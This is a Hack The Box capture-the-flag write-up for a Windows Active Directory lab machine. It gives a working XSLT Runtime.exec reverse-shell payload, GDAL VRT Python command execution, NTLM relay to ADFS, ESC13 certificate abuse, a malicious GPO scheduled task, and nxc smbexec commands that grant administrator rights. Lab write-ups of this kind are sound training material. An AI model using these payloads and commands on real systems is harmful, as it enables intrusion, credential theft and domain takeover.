# RedEye Windows Hard HTB Machine Writeup

## Summary

RedEye is a multi-stage Windows/Active Directory machine. The initial foothold is obtained through GeoNetwork's formatter/GDAL processing chain, which leads to secrets in the airport GIS ingestion service. Those credentials provide Rocket.Chat access, where a bot can be used to coerce Owen's authentication. Owen's authentication is relayed through ADFS to obtain an Owen Rocket.Chat session, revealing a temporary Isabel credential. Isabel is then used for an ESC13 certificate attack and a delegated Group Policy link attack that results in code execution on the domain controller.

The flags were submitted successfully on HTB. Flag values and reusable credentials are intentionally redacted.

## Reconnaissance

The external scan exposed four TCP services:

```text
22/tcp    OpenSSH
80/tcp    nginx -> geo.airways.htb
443/tcp   HTTPS
3000/tcp  nginx -> Rocket.Chat
```

The important virtual hosts discovered during enumeration were `geo.airways.htb`, `chat.airways.htb`, and `sts.airways.htb`.

## 1. GeoNetwork foothold

GeoNetwork exposed a formatter workflow that accepted attacker-controlled transformation data. The vulnerable formatter used Java/Saxon functionality, allowing a stylesheet to invoke `java.lang.Runtime` and start a shell:

```xml
<xsl:variable name="runtime" select="Runtime:getRuntime()"
              xmlns:Runtime="java:java.lang.Runtime"/>
<xsl:value-of select="Runtime:exec($runtime,
              '/bin/bash /tmp/redeye-reverse.sh')"
              xmlns:Runtime="java:java.lang.Runtime"/>
```

The stylesheet was uploaded through the formatter endpoint and triggered by requesting the generated metadata/formatter result. The resulting shell was on GN01 as the GeoNetwork service account.

The GDAL VRT processing path also allowed a Python pixel function to execute operating-system commands. A minimal proof of execution was:

```xml
<PixelFunctionCode><![CDATA[
import os
def redeye(in_ar, out_ar, xoff, yoff, xsize, ysize,
           raster_xsize, raster_ysize, buf_radius, gt, **kwargs):
    os.system("id > /srv/gis/spool/incoming/gisops-id.txt")
    out_ar[:] = 1
    return 0
]]></PixelFunctionCode>
```

The working payloads are preserved in [cases/redeye/scripts](cases/redeye/scripts), including `redeye-exec.xsl`, `redeye-reverse.sh`, and `redeye-gisops-exec.vrt`.

## 2. Recovering the GIS and chat credentials

After obtaining the shell, service configuration identified the `aodb-ingest.service` process and its environment file. The important disclosure was:

```bash
systemctl cat aodb-ingest.service
cat /etc/airport-gis/notify.env
```

The environment file contained credentials for the airport notification integration. The same service account could authenticate to Rocket.Chat; the actual values are omitted here.

## 3. Rocket.Chat coercion and ADFS relay

With the recovered chat credentials, I authenticated to Rocket.Chat and sent links to Owen Fletcher through the bot workflow. The links referenced an attacker-controlled UNC/HTTP resource. When the bot opened them, its Windows client attempted NTLM authentication.

The captured authentication was relayed to `sts.airways.htb` using the supplied relay wrapper. The relevant execution shape was:

```bash
proxychains4 python3 cases/redeye/scripts/relay_sts_wrapper.py \
  -t smb://<target> \
  -c '<command>' \
  --smb2support --remove-mic --keep-relaying -debug
```

The ADFS relay completed the SAML login flow and produced an Owen Rocket.Chat session. Owen's messages contained a temporary password for Isabel.

## 4. Isabel and ESC13

The temporary password was changed to a stable SMB password with `smbpasswd`:

```bash
smbpasswd -r <dc-host> -U Isabel.O
```

Certificate-template enumeration then showed that Isabel could enroll in `GroupPolicy_Audit` through `GP Management`. The template had client authentication enabled and was associated with an issuance policy linked to `GPO-Auditors`, making it an ESC13 path.

The relevant checks were:

```bash
certipy find -u Isabel.O -p '<redacted>' \
  -dc-ip <dc-ip> -vulnerable
```

The certificate request/authentication sequence produced a Kerberos cache for Isabel with the `GPO-Auditors` group membership represented by the certificate's issuance policy. That cache was used for the LDAP operations required by OUned.

## 5. WriteGPLink and OUned

`GPO-Auditors` had permission to write the `gPLink` attribute on the IT OU. A controlled computer account, `REDGPO2$`, was created and given the LDAP/SPN information required by OUned. Its DNS record pointed to the attacker-controlled policy server.

The OUned configuration targeted:

```text
OU=IT,OU=Departments,DC=airways,DC=htb
domain=airways.htb
dc=DC01.airways.htb
username=Isabel.O
kerberos=true
```

The command module was a Group Policy Preference immediate scheduled task. The first task added Gabby to the local Administrators group on DC01:

```ini
[COMMANDS]
command=net localgroup Administrators AIRWAYS\Gabby.T /add
command-type=user
command-shell=cmd
```

OUned modified the IT OU's `gPLink`, served the generated `gpt.ini` and `ScheduledTasks.xml`, and the DC fetched the policy during `gpupdate /force` in an Isabel RDP session.

The resulting access was verified with:

```bash
nxc smb <dc-ip> -d AIRWAYS -u gabby.t -p '<redacted>' --shares
```

The DC returned `Pwn3d!`, confirming administrative SMB execution. The root flag was read with an SMB execution method:

```bash
nxc smb <dc-ip> -d AIRWAYS -u gabby.t -p '<redacted>' \
  --exec-method smbexec \
  -x 'type C:\Users\Administrator\Desktop\root.txt'
```

## 6. Recovering the workstation user flag

The reset instance no longer had Owen in the local Administrators group on WKSTN01. Because the DC was already controlled through the policy task, the domain membership was restored from a SYSTEM-level DC command:

```cmd
net group "Domain Admins" Owen.F /add /domain
```

Owen's recovered NT hash then authenticated to WKSTN01 with administrative rights:

```bash
nxc smb <wkstn-ip> -d AIRWAYS -u Owen.F -H '<redacted>' --shares
nxc smb <wkstn-ip> -d AIRWAYS -u Owen.F -H '<redacted>' \
  --exec-method smbexec \
  -x 'type C:\Users\Administrator\Desktop\user.txt'
```
